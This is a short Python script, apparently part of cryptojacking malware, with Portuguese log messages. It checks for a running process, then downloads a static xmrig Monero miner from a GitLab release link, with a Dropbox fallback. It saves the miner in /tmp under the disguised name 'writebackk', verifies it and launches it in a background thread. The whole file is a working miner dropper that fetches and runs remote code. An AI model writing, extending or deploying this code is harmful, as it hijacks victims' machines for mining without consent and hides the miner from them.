from exec import uname
from exec import raw
from exec import exec_vk
from proc import proc

import threading , os , subprocess , re


def miner():



    pc = proc()    
    if pc == 'ok':
      print('witebackk em execucao')
      return



    ret_os = os.system('ls /tmp/writebackk')
    if ret_os == 0:
      print('writebackk ja ta abaixado executando ')
           
      t = threading.Thread(target=exec_vk, daemon=True)
      t.start()
      return
    


    archName = uname()
    if archName == "amd_64":
        raw("khttps://gitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static")
      
       
        v = subprocess.getoutput('cd /tmp ; ./writebackk -V')
        r = re.search('libuv', v)
        if (r):
         rr = re.search('hwloc', v)
         if (rr):
           print('writebackk down ok')

        

        else:
          print('writebackk not  down in  gitlab  try dropbox')  
          raw("https://www.dropbox.com/scl/fi/gowisyv48mg2stbq5zuiw/xmrig?rlkey=birs6p8l3k5gpypqqasnjtmlp&st=vmshs344&dl=1")
            









